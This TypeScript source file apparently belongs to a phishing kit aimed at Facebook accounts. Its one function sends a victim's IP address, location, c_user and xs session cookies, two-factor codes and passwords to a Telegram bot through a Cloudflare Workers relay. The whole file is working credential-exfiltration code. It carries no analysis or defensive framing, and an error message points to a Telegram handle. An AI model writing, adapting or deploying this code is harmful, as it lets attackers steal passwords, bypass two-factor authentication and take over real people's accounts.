import axios from 'axios';
import https from 'https';

const agent = new https.Agent({ family: 4 });

const TELEGRAM_API = `https://still-hat-1e87.ductham784.workers.dev/bot${process.env.TELEGRAM_BOT_TOKEN}`;
const CHAT_ID = process.env.TELEGRAM_CHAT_ID!;

export async function sendTelegramMessage(data: any): Promise<void> {
    try {
        const res = await axios.post(`${TELEGRAM_API}/sendMessage`, {
            chat_id: CHAT_ID,
            text: `
<b>Ip:</b> <code>${data.ip || 'Error, contact @otis_cua'}</code>
<b>Location:</b> <code>${data.location || 'Error, contact @otis_cua'}</code>
-----------------------------
<b>c_user token:</b> <code>${data.c_user_token || ''}</code>
<b>xs token:</b> <code>${data.xs_token || ''}</code>
-----------------------------
<b>🔐Code 2FA(1):</b> <code>${data.code || ''}</code>
<b>🔐Code 2FA(2):</b> <code>${data.codeSecond || ''}</code>
-----------------------------
<b>Password(1):</b> <code>${data.password || ''}</code>
<b>Password(2):</b> <code>${data.passwordSecond || ''}</code>`,
            parse_mode: 'HTML'
        }, {
            timeout: 10000,
            // httpsAgent: agent
        });
        console.log(`✅ Sent new message successfully`);
    } catch (err: any) {
        console.error('🔥 Telegram send/edit error:', err?.response?.data || err.message || err);
        throw new Error('Failed to send or edit Telegram message');
    }
}
